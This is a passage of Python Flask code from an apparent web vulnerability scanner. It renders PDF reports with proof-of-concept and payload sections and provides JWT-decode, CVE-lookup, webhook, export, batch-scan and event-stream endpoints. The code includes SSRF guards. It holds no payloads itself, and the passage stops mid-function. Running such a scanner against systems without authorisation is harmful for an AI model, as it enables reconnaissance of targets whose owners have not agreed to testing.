                pdf.cell(col_w[5], 5, owasp, border=1, align='C')
                pdf.set_text_color(139, 92, 246)
                mitre = safe_text((f.get('mitre','') or '')[:8])
                pdf.cell(col_w[6], 5, mitre, border=1, align='C')
                pdf.set_text_color(24, 24, 27)
                pdf.cell(col_w[7], 5, safe_text((f.get('exploit','') or '')[:12]), border=1, align='C')
                pdf.ln()
        else:
            add_text('No findings discovered during scan.', 10)

        # ─── SECTION 5: DETAILED FINDINGS WITH REMEDIATION & POC ───
        if findings:
            section_header('DETAILED FINDINGS WITH REMEDIATION & POC', 5)
            add_text('This section provides detailed analysis of each vulnerability including proof-of-concept steps, '
                     'impact assessment, and step-by-step remediation guidance.', 9)
            pdf.ln(3)

            sorted_findings = sorted(findings, key=lambda x: {'critical': 0, 'high': 1, 'medium': 2, 'low': 3, 'info': 4}.get(x.get('sev', 'info'), 5))

            for idx, f in enumerate(sorted_findings):
                sev = f.get('sev', 'info')
                c = sev_colors.get(sev, (113,113,122))

                # Check if we need a new page
                if pdf.get_y() > 160:
                    pdf.add_page()

                # ── Finding header: clean text-based, no colored bar ──
                pdf.set_x(14)
                pdf.set_text_color(30, 30, 40)
                pdf.set_font('Helvetica', 'B', 11)
                pdf.cell(150, 7, safe_text(f'Finding #{idx+1}: {f.get("title", "")}'))
                pdf.set_font('Helvetica', 'B', 10)
                pdf.set_text_color(*c)
                pdf.cell(32, 7, f'[{sev.upper()}]', align='R')
                pdf.ln(9)

                # ── Thin separator line ──
                pdf.set_draw_color(*c)
                pdf.set_line_width(0.5)
                pdf.line(14, pdf.get_y(), 196, pdf.get_y())
                pdf.ln(4)

                # ── Metadata table: 3 rows x 2 cols ──
                cve_val = safe_text(f.get('cve', '') or 'N/A')
                cvss_val = safe_text(str(f.get('cvss', '') or 'N/A'))
                asset_val = safe_text(f.get('asset', '') or 'N/A')
                exploit_val = safe_text(f.get('exploit', '') or 'N/A')
                owasp_val = safe_text(f.get('owasp', '') or 'N/A')
                mitre_val = safe_text(f.get('mitre', '') or 'N/A')

                my = pdf.get_y()
                pdf.set_fill_color(248, 248, 250)
                pdf.rect(14, my, 182, 18, 'F')

                # Row 0
                pdf.set_xy(16, my + 1)
                pdf.set_text_color(100, 100, 110)
                pdf.set_font('Helvetica', '', 8)
                pdf.cell(18, 5, 'CVE:')
                pdf.set_text_color(30, 30, 40)
                pdf.set_font('Helvetica', 'B', 8)
                pdf.cell(73, 5, cve_val)

                pdf.set_text_color(100, 100, 110)
                pdf.set_font('Helvetica', '', 8)
                pdf.cell(20, 5, 'CVSS:')
                pdf.set_text_color(30, 30, 40)
                pdf.set_font('Helvetica', 'B', 8)
                pdf.cell(70, 5, cvss_val)

                # Row 1
                pdf.set_xy(16, my + 7)
                pdf.set_text_color(100, 100, 110)
                pdf.set_font('Helvetica', '', 8)
                pdf.cell(18, 5, 'Asset:')
                pdf.set_text_color(30, 30, 40)
                pdf.set_font('Helvetica', 'B', 8)
                pdf.cell(73, 5, asset_val[:45])

                pdf.set_text_color(100, 100, 110)
                pdf.set_font('Helvetica', '', 8)
                pdf.cell(20, 5, 'OWASP:')
                pdf.set_text_color(59, 130, 246)
                pdf.set_font('Helvetica', 'B', 8)
                pdf.cell(70, 5, owasp_val)

                pdf.set_y(my + 20)

                # ── Render PoC sections ──
                poc_items = build_poc_section(f)
                # All section headers use a single neutral dark-grey bar (no red/orange
                # highlighting). Section text is rendered in white on the bar.
                section_bar_color = (60, 60, 70)

                for pi in poc_items:
                    text = safe_text(pi)

                    # Detect section headers
                    if text.startswith('=== ') and text.endswith(' ==='):
                        section_name = text.replace('=== ', '').replace(' ===', '').strip()
                        if pdf.get_y() > 262:
                            pdf.add_page()
                        pdf.ln(2)
                        pdf.set_fill_color(*section_bar_color)
                        pdf.rect(14, pdf.get_y(), 182, 5.5, 'F')
                        pdf.set_text_color(255, 255, 255)
                        pdf.set_font('Helvetica', 'B', 7.5)
                        pdf.set_x(16)
                        pdf.cell(178, 5, section_name, align='L')
                        pdf.set_y(pdf.get_y() + 7)
                        continue

                    if not text.strip():
                        continue

                    if pdf.get_y() > 270:
                        pdf.add_page()

                    pdf.set_text_color(40, 40, 50)
                    pdf.set_font('Helvetica', '', 7.5)

                    # HTTP request/response blocks
                    if text.startswith('  GET ') or text.startswith('  POST ') or text.startswith('  PUT ') or text.startswith('  DELETE ') or text.startswith('  curl ') or text.startswith('  $ '):
                        pdf.set_x(16)
                        pdf.set_font('Courier', '', 7)
                        pdf.set_text_color(30, 30, 40)
                        # Light gray background for code blocks
                        iy = pdf.get_y()
                        pdf.set_fill_color(245, 245, 248)
                        pdf.rect(16, iy, 176, 4.2, 'F')
                        pdf.set_x(18)
                        pdf.multi_cell(172, 4.2, text)
                    elif text.startswith('  Response:') or text.startswith('  < HTTP/') or text.startswith('  [INFO]') or text.startswith('  [*]'):
                        pdf.set_x(16)
                        pdf.set_font('Courier', '', 7)
                        pdf.set_text_color(60, 60, 70)
                        iy = pdf.get_y()
                        pdf.set_fill_color(245, 245, 248)
                        pdf.rect(16, iy, 176, 4.2, 'F')
                        pdf.set_x(18)
                        pdf.multi_cell(172, 4.2, text)
                    elif text.startswith('  Host:') or text.startswith('  User-Agent:') or text.startswith('  Accept:') or text.startswith('  Authorization:') or text.startswith('  Cookie:') or text.startswith('  Set-Cookie:') or text.startswith('  Content-Type:') or text.startswith('  Access-Control'):
                        pdf.set_x(16)
                        pdf.set_font('Courier', '', 7)
                        pdf.set_text_color(80, 80, 90)
                        pdf.set_x(18)
                        pdf.multi_cell(172, 4, text)
                    # Header labels
                    elif text.startswith('  Observation:') or text.startswith('  Observations:'):
                        pdf.set_x(16)
                        pdf.set_font('Helvetica', 'BI', 7.5)
                        pdf.set_text_color(22, 163, 74)
                        pdf.multi_cell(178, 4.5, text.strip())
                    # NOTE: stale "BEFORE LOGIN" / "AFTER LOGIN" / "TESTING STEPS:" style
                    # branches were removed — those headings are no longer generated by
                    # build_poc_section (replaced by REAL EVIDENCE / EXPLOIT STEPS).
                    # Numbered steps
                    elif text.strip() and text.strip()[0].isdigit() and '. ' in text[:5]:
                        pdf.set_x(16)
                        num_part = text.strip().split('. ', 1)
                        pdf.set_font('Helvetica', 'B', 7.5)
                        pdf.set_text_color(59, 130, 246)
                        pdf.cell(12, 4.5, num_part[0] + '.')
                        pdf.set_font('Helvetica', '', 7.5)
                        pdf.set_text_color(40, 40, 50)
                        if len(num_part) > 1:
                            pdf.multi_cell(164, 4.5, num_part[1])
                        else:
                            pdf.ln(4.5)
                    # Evidence items
                    elif text.strip() and text.strip()[0].isdigit() and '.' in text[:3]:
                        pdf.set_x(16)
                        pdf.set_font('Helvetica', '', 7.5)
                        pdf.set_text_color(40, 40, 50)
                        pdf.multi_cell(178, 4.5, text.strip())
                    # Lines starting with bullet/dash
                    elif text.startswith('  - ') or text.startswith('    - '):
                        pdf.set_x(20)
                        pdf.set_font('Helvetica', '', 7.5)
                        pdf.set_text_color(60, 60, 70)
                        pdf.multi_cell(172, 4.5, text.strip())
                    # Impact/risk text
                    elif text.startswith('CRITICAL:') or text.startswith('HIGH:') or text.startswith('MEDIUM:') or text.startswith('LOW:'):
                        pdf.set_x(16)
                        pdf.set_font('Helvetica', 'B', 7.5)
                        pdf.set_text_color(227, 30, 36)
                        pdf.multi_cell(178, 4.5, text)
                    elif text.startswith('CVSS '):
                        pdf.set_x(16)
                        pdf.set_font('Helvetica', 'B', 7.5)
                        pdf.set_text_color(234, 88, 12)
                        pdf.multi_cell(178, 4.5, text)
                    # Payload lines (indented with Payload or specific attack patterns)
                    elif 'Payload' in text or 'payload' in text:
                        pdf.set_x(16)
                        iy = pdf.get_y()
                        pdf.set_fill_color(255, 250, 240)
                        pdf.rect(16, iy, 176, 4.2, 'F')
                        pdf.set_font('Courier', '', 7)
                        pdf.set_text_color(180, 80, 0)
                        pdf.set_x(18)
                        pdf.multi_cell(172, 4.2, text.strip())
                    # Exploit PoC code
                    elif '<script>' in text or 'fetch(' in text or '.then(' in text:
                        pdf.set_x(16)
                        iy = pdf.get_y()
                        pdf.set_fill_color(255, 245, 245)
                        pdf.rect(16, iy, 176, 4.2, 'F')
                        pdf.set_font('Courier', '', 7)
                        pdf.set_text_color(180, 40, 40)
                        pdf.set_x(18)
                        pdf.multi_cell(172, 4.2, text)
                    # Remaining body text (HTTP bodies, etc.)
                    elif text.startswith('  ') and not text.startswith('   '):
                        pdf.set_x(16)
                        pdf.set_font('Courier', '', 7)
                        pdf.set_text_color(80, 80, 90)
                        pdf.set_x(18)
                        pdf.multi_cell(172, 4, text)
                    else:
                        pdf.set_x(16)
                        pdf.set_font('Helvetica', '', 7.5)
                        pdf.set_text_color(50, 50, 60)
                        pdf.multi_cell(178, 4.5, text)

                pdf.ln(3)

                # ── Remediation Section ──
                if pdf.get_y() > 240:
                    pdf.add_page()

                ry = pdf.get_y()
                pdf.set_fill_color(22, 163, 74)
                pdf.rect(14, ry, 182, 5.5, 'F')
                pdf.set_xy(16, ry + 0.5)
                pdf.set_text_color(255, 255, 255)
                pdf.set_font('Helvetica', 'B', 7.5)
                pdf.cell(178, 5, 'REMEDIATION RECOMMENDATIONS')
                pdf.set_y(ry + 7)

                rem = finding_remediation(f)
                lines = rem.split(' | ')
                for line in lines:
                    if pdf.get_y() > 272:
                        pdf.add_page()
                    text = safe_text(line.strip())
                    if not text:
                        continue
                    pdf.set_x(16)
                    if text.startswith('Step '):
                        parts = text.split(': ', 1)
                        pdf.set_font('Helvetica', 'B', 7.5)
                        pdf.set_text_color(22, 163, 74)
                        step_text = parts[0] + ':' if len(parts) > 1 else parts[0]
                        pdf.cell(20, 4.5, step_text)
                        pdf.set_font('Helvetica', '', 7.5)
                        pdf.set_text_color(40, 40, 50)
                        detail = parts[1] if len(parts) > 1 else ''
                        pdf.multi_cell(156, 4.5, detail)
                    else:
                        pdf.set_font('Helvetica', '', 7.5)
                        pdf.set_text_color(60, 60, 70)
                        pdf.multi_cell(178, 4.5, text)
                pdf.ln(5)

                # ── Separator ──
                if pdf.get_y() < 270:
                    pdf.set_draw_color(220, 220, 225)
                    pdf.set_line_width(0.3)
                    pdf.line(14, pdf.get_y(), 196, pdf.get_y())
                    pdf.ln(6)

        # ─── SECTION 6: SECURITY HEADERS ───
        hdrs = state_copy.get('header_data', {})
        missing_hdrs = hdrs.get('missing_security', [])
        if missing_hdrs:
            section_header('SECURITY HEADERS ANALYSIS', 6)
            add_text(f'The following {len(missing_hdrs)} security headers are missing from the target. '
                     'Missing security headers can expose the application to various attacks.', 9)
            pdf.ln(3)

            # Table with proper styling
            pdf.set_font('Helvetica', 'B', 8)
            pdf.set_fill_color(30, 30, 40)
            pdf.set_text_color(255, 255, 255)
            pdf.set_x(14)
            pdf.cell(50, 7, 'Header Name', border=0, fill=True, align='C')
            pdf.cell(136, 7, 'Remediation Guidance', border=0, fill=True, align='C')
            pdf.ln()

            # Alternating row colors
            for i, hdr in enumerate(missing_hdrs):
                if pdf.get_y() > 270:
                    pdf.add_page()
                    # Repeat header on new page
                    pdf.set_font('Helvetica', 'B', 8)
                    pdf.set_fill_color(30, 30, 40)
                    pdf.set_text_color(255, 255, 255)
                    pdf.set_x(14)
                    pdf.cell(50, 7, 'Header Name', border=0, fill=True, align='C')
                    pdf.cell(136, 7, 'Remediation Guidance', border=0, fill=True, align='C')
                    pdf.ln()

                rem = SECURITY_HEADER_REMEDIATIONS.get(hdr, 'Implement this security header.')
                # Alternating row background
                if i % 2 == 0:
                    pdf.set_fill_color(248, 248, 250)
                else:
                    pdf.set_fill_color(255, 255, 255)

                pdf.set_font('Helvetica', 'B', 8)
                pdf.set_text_color(30, 30, 40)
                pdf.set_x(14)
                pdf.cell(50, 6, safe_text(hdr), border=0, fill=True)
                pdf.set_font('Helvetica', '', 8)
                pdf.set_text_color(60, 60, 70)
                pdf.cell(136, 6, safe_text(rem[:100]), border=0, fill=True)
                pdf.ln()

            pdf.ln(5)

        # ─── SECTION 7: TECHNOLOGIES DETECTED ───
        tech_data = state_copy.get('tech_data', {})
        techs = tech_data.get('technologies', [])
        if techs:
            if pdf.get_y() > 200:
                pdf.add_page()
            else:
                pdf.ln(8)

            # Section header with consistent styling
            pdf.set_fill_color(30, 30, 40)
            pdf.rect(0, pdf.get_y(), 210, 14, 'F')
            pdf.set_text_color(255, 255, 255)
            pdf.set_font('Helvetica', 'B', 12)
            pdf.set_y(pdf.get_y() + 3)
            pdf.cell(0, 10, '  TECHNOLOGY STACK', new_x='LMARGIN', new_y='NEXT')
            pdf.ln(8)

            # Table header
            pdf.set_font('Helvetica', 'B', 8)
            pdf.set_fill_color(30, 30, 40)
            pdf.set_text_color(255, 255, 255)
            pdf.set_x(14)
            pdf.cell(30, 7, 'Category', border=0, fill=True, align='C')
            pdf.cell(50, 7, 'Technology', border=0, fill=True, align='C')
            pdf.cell(30, 7, 'Version', border=0, fill=True, align='C')
            pdf.cell(30, 7, 'Confidence', border=0, fill=True, align='C')
            pdf.cell(46, 7, 'Status', border=0, fill=True, align='C')
            pdf.ln()

            # Group by category
            categories = {}
            for t in techs:
                cat = t.get('category', 'Other')
                if cat not in categories:
                    categories[cat] = []
                categories[cat].append(t)

            row_idx = 0
            for cat, items in sorted(categories.items()):
                for item in items:
                    if pdf.get_y() > 270:
                        pdf.add_page()
                        # Repeat header on new page
                        pdf.set_font('Helvetica', 'B', 8)
                        pdf.set_fill_color(30, 30, 40)
                        pdf.set_text_color(255, 255, 255)
                        pdf.set_x(14)
                        pdf.cell(30, 7, 'Category', border=0, fill=True, align='C')
                        pdf.cell(50, 7, 'Technology', border=0, fill=True, align='C')
                        pdf.cell(30, 7, 'Version', border=0, fill=True, align='C')
                        pdf.cell(30, 7, 'Confidence', border=0, fill=True, align='C')
                        pdf.cell(46, 7, 'Status', border=0, fill=True, align='C')
                        pdf.ln()

                    name = item.get('name', '')
                    ver = item.get('version', 'detected')
                    conf = item.get('confidence', 'medium')

                    # Alternating row background
                    if row_idx % 2 == 0:
                        pdf.set_fill_color(248, 248, 250)
                    else:
                        pdf.set_fill_color(255, 255, 255)

                    pdf.set_font('Helvetica', '', 8)
                    pdf.set_text_color(60, 60, 70)
                    pdf.set_x(14)
                    pdf.cell(30, 6, safe_text(cat), border=0, fill=True)
                    pdf.set_font('Helvetica', 'B', 8)
                    pdf.set_text_color(30, 30, 40)
                    pdf.cell(50, 6, safe_text(name), border=0, fill=True)

                    # Version with status indicator
                    if ver and ver != 'detected':
                        pdf.set_font('Helvetica', 'B', 8)
                        pdf.set_text_color(22, 163, 74)
                        pdf.cell(30, 6, safe_text(ver), border=0, fill=True, align='C')
                    else:
                        pdf.set_font('Helvetica', '', 8)
                        pdf.set_text_color(120, 120, 130)
                        pdf.cell(30, 6, 'Unknown', border=0, fill=True, align='C')

                    # Confidence
                    pdf.set_font('Helvetica', '', 8)
                    pdf.set_text_color(60, 60, 70)
                    pdf.cell(30, 6, safe_text(conf.title()), border=0, fill=True, align='C')

                    # Status badge
                    if ver and ver != 'detected':
                        pdf.set_fill_color(22, 163, 74)
                        pdf.set_text_color(255, 255, 255)
                        pdf.set_font('Helvetica', 'B', 7)
                        pdf.cell(46, 6, 'DETECTED', border=0, fill=True, align='C')
                    else:
                        pdf.set_fill_color(200, 200, 210)
                        pdf.set_text_color(60, 60, 70)
                        pdf.set_font('Helvetica', '', 7)
                        pdf.cell(46, 6, 'PATTERN MATCH', border=0, fill=True, align='C')

                    pdf.ln()
                    row_idx += 1

            pdf.ln(5)

            # Vulnerabilities in technologies
            vulns = tech_data.get('vulnerabilities', [])
            if vulns:
                if pdf.get_y() > 220:
                    pdf.add_page()

                pdf.ln(3)
                pdf.set_x(14)
                pdf.set_text_color(227, 30, 36)
                pdf.set_font('Helvetica', 'B', 10)
                pdf.cell(0, 6, 'VULNERABLE TECHNOLOGIES', new_x='LMARGIN', new_y='NEXT')
                pdf.ln(2)

                # Vulnerability table header
                pdf.set_font('Helvetica', 'B', 8)
                pdf.set_fill_color(227, 30, 36)
                pdf.set_text_color(255, 255, 255)
                pdf.set_x(14)
                pdf.cell(50, 7, 'Technology', border=0, fill=True, align='C')
                pdf.cell(30, 7, 'Version', border=0, fill=True, align='C')
                pdf.cell(30, 7, 'CVE', border=0, fill=True, align='C')
                pdf.cell(76, 7, 'Description', border=0, fill=True, align='C')
                pdf.ln()

                for i, v in enumerate(vulns):
                    if pdf.get_y() > 260:
                        pdf.add_page()

                    # Alternating rows
                    if i % 2 == 0:
                        pdf.set_fill_color(255, 245, 245)
                    else:
                        pdf.set_fill_color(255, 255, 255)

                    pdf.set_font('Helvetica', 'B', 8)
                    pdf.set_text_color(30, 30, 40)
                    pdf.set_x(14)
                    pdf.cell(50, 6, safe_text(v.get('technology', '')), border=0, fill=True)
                    pdf.cell(30, 6, safe_text(v.get('version', '')), border=0, fill=True, align='C')
                    pdf.set_text_color(227, 30, 36)
                    pdf.cell(30, 6, safe_text(v.get('cve', '')), border=0, fill=True, align='C')
                    pdf.set_text_color(60, 60, 70)
                    pdf.set_font('Helvetica', '', 7)
                    pdf.cell(76, 6, safe_text(v.get('description', '')[:70]), border=0, fill=True)
                    pdf.ln()

        # ─── SECTION 8: OPEN PORTS ───
        ports = state_copy.get('port_data', [])
        if ports:
            if pdf.get_y() > 200:
                pdf.add_page()
            else:
                pdf.ln(8)

            # Section header
            pdf.set_fill_color(30, 30, 40)
            pdf.rect(0, pdf.get_y(), 210, 14, 'F')
            pdf.set_text_color(255, 255, 255)
            pdf.set_font('Helvetica', 'B', 12)
            pdf.set_y(pdf.get_y() + 3)
            pdf.cell(0, 10, '  6. OPEN PORTS & SERVICES', new_x='LMARGIN', new_y='NEXT')
            pdf.ln(8)

            add_text(f'Total open ports discovered: {len(ports)}', 9)
            pdf.ln(2)

            # Table header with consistent styling
            pdf.set_font('Helvetica', 'B', 8)
            pdf.set_fill_color(30, 30, 40)
            pdf.set_text_color(255, 255, 255)
            pdf.set_x(14)
            pdf.cell(25, 7, 'Port', border=0, fill=True, align='C')
            pdf.cell(35, 7, 'Service', border=0, fill=True, align='C')
            pdf.cell(40, 7, 'IP Address', border=0, fill=True, align='C')
            pdf.cell(87, 7, 'Banner / Version', border=0, fill=True, align='C')
            pdf.ln()

            high_risk_ports = [21, 23, 445, 3306, 3389, 6379, 27017]

            for i, p in enumerate(ports[:30]):
                if pdf.get_y() > 270:
                    pdf.add_page()
                    # Repeat header on new page
                    pdf.set_font('Helvetica', 'B', 8)
                    pdf.set_fill_color(30, 30, 40)
                    pdf.set_text_color(255, 255, 255)
                    pdf.set_x(14)
                    pdf.cell(25, 7, 'Port', border=0, fill=True, align='C')
                    pdf.cell(35, 7, 'Service', border=0, fill=True, align='C')
                    pdf.cell(40, 7, 'IP Address', border=0, fill=True, align='C')
                    pdf.cell(87, 7, 'Banner / Version', border=0, fill=True, align='C')
                    pdf.ln()

                is_high = p.get('port') in high_risk_ports

                # Alternating row background
                if i % 2 == 0:
                    pdf.set_fill_color(248, 248, 250)
                else:
                    pdf.set_fill_color(255, 255, 255)

                pdf.set_x(14)
                if is_high:
                    pdf.set_text_color(200, 30, 30)
                    pdf.set_font('Helvetica', 'B', 8)
                else:
                    pdf.set_text_color(30, 30, 40)
                    pdf.set_font('Helvetica', '', 8)

                pdf.cell(25, 6, safe_text(str(p.get('port', ''))), border=0, fill=True, align='C')
                pdf.cell(35, 6, safe_text((p.get('service','') or '')[:20]), border=0, fill=True, align='C')
                pdf.cell(40, 6, safe_text((p.get('ip','') or '')[:20]), border=0, fill=True, align='C')

                # Banner with risk indicator
                banner = safe_text((p.get('banner','') or '')[:50])
                if is_high:
                    pdf.set_fill_color(255, 235, 235)
                    pdf.cell(87, 6, f'HIGH RISK - {banner}', border=0, fill=True)
                else:
                    pdf.cell(87, 6, banner, border=0, fill=True)
                pdf.ln()

            pdf.ln(5)

        # ─── SECTION 9: RECOMMENDATIONS ───
        section_header('RECOMMENDATIONS SUMMARY', 9)
        add_text('Based on the assessment findings, the following prioritized actions are recommended:', 9)
        pdf.ln(3)

        # Recommendations with clean card-style layout
        def add_recommendation_block(title, color, items, timeframe):
            if pdf.get_y() > 240:
                pdf.add_page()
            # Header with color accent
            pdf.set_fill_color(*color)
            pdf.rect(14, pdf.get_y(), 4, 22, 'F')
            pdf.set_xy(22, pdf.get_y() + 2)
            pdf.set_text_color(30, 30, 40)
            pdf.set_font('Helvetica', 'B', 10)
            pdf.cell(0, 6, safe_text(title), new_x='LMARGIN', new_y='NEXT')
            pdf.set_x(22)
            pdf.set_text_color(100, 100, 110)
            pdf.set_font('Helvetica', '', 8)
            pdf.cell(0, 5, safe_text(timeframe), new_x='LMARGIN', new_y='NEXT')
            pdf.set_x(22)
            pdf.set_text_color(60, 60, 70)
            pdf.set_font('Helvetica', '', 9)
            for item in items:
                pdf.set_x(22)
                pdf.cell(5, 5, '-', new_x='RIGHT')
                pdf.cell(170, 5, safe_text(item), new_x='LMARGIN', new_y='NEXT')
            pdf.ln(4)

        if critical_cnt > 0:
            add_recommendation_block(
                'IMMEDIATE ACTIONS',
                (227, 30, 36),
                [
                    f'Remediate all {critical_cnt} critical vulnerabilities immediately',
                    'Isolate affected systems if exploitation is active',
                    'Enable enhanced monitoring and logging',
                    'Notify incident response team'
                ],
                'Timeframe: Within 24 hours'
            )

        if high_cnt > 0:
            add_recommendation_block(
                'SHORT TERM ACTIONS',
                (234, 88, 12),
                [
                    f'Address all {high_cnt} high-severity vulnerabilities',
                    'Implement WAF rules for injection-type vulnerabilities',
                    'Review and harden security configurations',
                    'Conduct targeted code review for affected components'
                ],
                'Timeframe: Within 1 week'
            )

        add_recommendation_block(
            'MEDIUM TERM ACTIONS',
            (202, 138, 4),
            [
                'Implement all missing security headers',
                'Review and update SSL/TLS configurations',
                'Address medium and low severity findings',
                'Conduct developer security training'
            ],
            'Timeframe: Within 30 days'
        )

        add_recommendation_block(
            'ONGOING SECURITY PRACTICES',
            (22, 163, 74),
            [
                'Establish regular vulnerability scanning schedule',
                'Implement security monitoring and alerting',
                'Develop and test incident response procedures',
                'Conduct periodic penetration testing'
            ],
            'Timeframe: Continuous'
        )

        # ─── FOOTER ───
        pdf.set_text_color(160, 160, 160)
        pdf.set_font('Helvetica', '', 7)
        pdf.ln(10)
        pdf.cell(0, 10, f'Security Assessment Report | {datetime.now().strftime("%Y-%m-%d %H:%M")} | CONFIDENTIAL', new_x='LMARGIN', new_y='NEXT', align='C')

        filename = f'infosec_report_{target}_{datetime.now().strftime("%Y%m%d_%H%M%S")}.pdf'
        pdf_bytes = bytes(pdf.output())
        return Response(
            pdf_bytes,
            mimetype='application/pdf',
            headers={'Content-Disposition': f'attachment; filename={filename}'}
        )
    except Exception as e:
        import traceback
        traceback.print_exc()
        return jsonify({'status': 'error', 'message': f'PDF generation failed: {str(e)}'}), 500


@app.route('/api/tools/jwt-decode', methods=['POST'])
@login_required
def jwt_decode():
    data = request.get_json() or {}
    token = data.get('token', '').strip()
    if not token or token.count('.') != 2:
        return jsonify({'status': 'error', 'message': 'Invalid JWT format'}), 400
    try:
        parts = token.split('.')
        header = json.loads(base64.urlsafe_b64decode(parts[0] + '=='))
        payload = json.loads(base64.urlsafe_b64decode(parts[1] + '=='))
        sig = parts[2][:20] + '...' if len(parts[2]) > 20 else parts[2]
        return jsonify({
            'status': 'ok',
            'header': header,
            'payload': payload,
            'algorithm': header.get('alg', 'unknown'),
            'signature': sig,
            'notes': 'Signature not verified — decoded client-side only'
        })
    except Exception as e:
        return jsonify({'status': 'error', 'message': f'Decode failed: {str(e)}'}), 400


@app.route('/api/tools/nvd-lookup', methods=['POST'])
@login_required
def nvd_lookup_api():
    data = request.get_json() or {}
    tech = data.get('technology', '').strip()
    ver = data.get('version', '').strip()
    if not tech:
        return jsonify({'status': 'error', 'message': 'Technology name required'}), 400
    cves = run_nvd_lookup(tech, ver)
    return jsonify({'status': 'ok', 'cves': cves, 'count': len(cves)})


PRIVATE_IPS = re.compile(r'^(127\.|10\.|172\.(1[6-9]|2\d|3[01])\.|192\.168\.|169\.254\.|0\.0\.0\.0|::1|fc00:|fe80:)')

def validate_webhook_url(url):
    # F-05: enforce http(s) only, resolve all addresses, block private/IMDS
    try:
        p = urlparse(url)
    except Exception:
        return False
    if p.scheme not in ('http', 'https'):
        return False
    host = p.hostname or ''
    if not host:
        return False
    # IP literal?
    if _is_private_ip(host) or host in _IMDS_IPS:
        return False
    # Resolve all addresses and check each
    try:
        infos = socket.getaddrinfo(host, None)
    except Exception:
        return False
    for fam, *_rest, sockaddr in infos:
        ip_str = sockaddr[0]
        if ip_str in _IMDS_IPS or _is_private_ip(ip_str):
            return False
    return True
    return True


@app.route('/api/notify/test', methods=['POST'])
@login_required
def notify_test():
    data = request.get_json() or {}
    channel = data.get('channel', 'console')
    msg = data.get('message', 'Test notification from Security Scanner')
    try:
        if channel == 'slack':
            webhook = data.get('webhook_url', '')
            if webhook:
                if not validate_webhook_url(webhook):
                    return jsonify({'status': 'error', 'message': 'Invalid webhook URL'}), 400
                req_lib.post(webhook, json={'text': msg}, timeout=8)
        elif channel == 'discord':
            webhook = data.get('webhook_url', '')
            if webhook:
                if not validate_webhook_url(webhook):
                    return jsonify({'status': 'error', 'message': 'Invalid webhook URL'}), 400
                req_lib.post(webhook, json={'content': msg}, timeout=8)
        log('info', f'[NOTIFY] {channel} notification sent: {msg[:50]}')
        return jsonify({'status': 'ok', 'channel': channel})
    except Exception as e:
        return jsonify({'status': 'error', 'message': str(e)}), 500


@app.route('/api/export/markdown', methods=['POST'])
@login_required
def export_markdown():
    target = scan_state['target'] or 'unknown.com'
    with LOCK:
        findings = scan_state['findings'][:]
        stats = dict(scan_state['stats'])
        score = scan_state['risk_score']
    # Sort by severity (Critical -> Info)
    sev_order = {'critical': 0, 'high': 1, 'medium': 2, 'low': 3, 'info': 4}
    findings = sorted(
        findings,
        key=lambda f: (sev_order.get((f.get('sev') or 'info').lower(), 4), -float(f.get('cvss') or 0) if str(f.get('cvss','')).replace('.','').isdigit() else 0)
    )
    lines = []
    lines.append(f'# INFOSEC Recon Report — {target}')
    lines.append(f'**Date:** {datetime.now().strftime("%Y-%m-%d %H:%M")}')
    lines.append(f'**Risk Score:** {score}/100')
    lines.append(f'**Total Findings:** {len(findings)}')
    lines.append('')
    lines.append('## Summary')
    lines.append(f'| Critical | High | Medium | Low | Info |')
    lines.append(f'|----------|------|--------|-----|------|')
    lines.append(f'| {stats.get("critical",0)} | {stats.get("high",0)} | {stats.get("medium",0)} | {stats.get("low",0)} | {stats.get("info",0)} |')
    lines.append('')
    if findings:
        lines.append('## Findings')
        lines.append('| Severity | Title | Asset | CVE | CVSS |')
        lines.append('|----------|-------|-------|-----|------|')
        for f in findings:
            lines.append(f'| {f.get("sev","").upper()} | {f.get("title","")} | {f.get("asset","")} | {f.get("cve","")} | {f.get("cvss","")} |')
    lines.append('')
    lines.append('---')
    lines.append(f'*Generated by Security Assessment Platform*')
    resp = Response('\n'.join(lines), mimetype='text/markdown')
    resp.headers['Content-Disposition'] = f'attachment; filename=infosec_report_{target}.md'
    return resp


@app.route('/api/batch/scan', methods=['POST'])
@login_required
@limiter.limit('3 per hour') if LIMITER_AVAILABLE else (lambda f: f)
def batch_scan():
    data = request.get_json() or {}
    targets = data.get('targets', [])
    if not targets or not isinstance(targets, list):
        return jsonify({'status': 'error', 'message': 'Provide a list of targets'}), 400
    targets = [re.sub(r'^https?://', '', t).split('/')[0].strip().lower() for t in targets if t.strip()]
    if not targets:
        return jsonify({'status': 'error', 'message': 'No valid targets'}), 400
    # F-04: SSRF guard for each target
    for t in targets:
        err, warn = _check_target_for_ssrf(t)
        if err:
            return jsonify({'status': 'error', 'message': f'{t}: {err}'}), 400
        if warn:
            log('warn', f'[SSRF] {warn}')
    with LOCK:
        scan_state['batch_targets'] = targets
    log('info', f'[BATCH] Queued {len(targets)} targets: {", ".join(targets[:5])}')

    def batch_worker():
        for t in targets:
            if not scan_state['scanning']:
                break
            log('info', f'[BATCH] Starting scan for {t}')
            run_full_scan(t)

    threading.Thread(target=batch_worker, daemon=True).start()
    return jsonify({'status': 'batch_started', 'targets': targets, 'count': len(targets)})


@app.route('/api/details/extended')
@login_required
def get_details_extended():
    with LOCK:
        return jsonify({
            'dirs': scan_state.get('dir_data', []),
            'js': scan_state.get('js_endpoints', []),
            'wayback': scan_state.get('wayback_urls', []),
            'emailsec': scan_state.get('emailsec_data', {}),
            'git_data': scan_state.get('git_data', {}),
            'sensitive_data': scan_state.get('sensitive_data', {}),
        })


# ─── SSE STREAM ENDPOINT ────────────────────────────────────────────────────

@app.route('/api/stream')
@login_required   # F-02
def sse_stream():
    try:
        initial_id = int(request.headers.get('Last-Event-ID', '0'))
    except (ValueError, TypeError):
        initial_id = 0
    def generate():
        last_id = initial_id
        idle_loops = 0
        try:
            while True:
                events = []
                with LOCK:
                    for e in SSE_EVENTS:
                        if e['id'] > last_id:
                            events.append(e)
                for e in events:
                    last_id = e['id']
                    idle_loops = 0
                    yield f"id: {e['id']}\nevent: {e['event']}\ndata: {json.dumps(e['data'])}\n\n"
                if not events:
                    idle_loops += 1
                    if idle_loops > 60:
                        break
                    yield ': heartbeat\n\n'
                time.sleep(0.5)
        except GeneratorExit:
            pass
        except Exception as ex:
            yield f"event: error\ndata: {json.dumps({'msg': str(ex)})}\n\n"
    return Response(generate(), mimetype='text/event-stream', headers={
        'Cache-Control': 'no-cache', 'Connection': 'keep-alive',
        'X-Accel-Buffering': 'no', 'Access-Control-Allow-Origin': request.host_url.rstrip('/')
    })


# ─── CI/CD WEBHOOK ENDPOINTS ───────────────────────────────────────────────

SCAN_JOBS = {}

@app.route('/api/scan/trigger', methods=['POST'])
def scan_trigger():
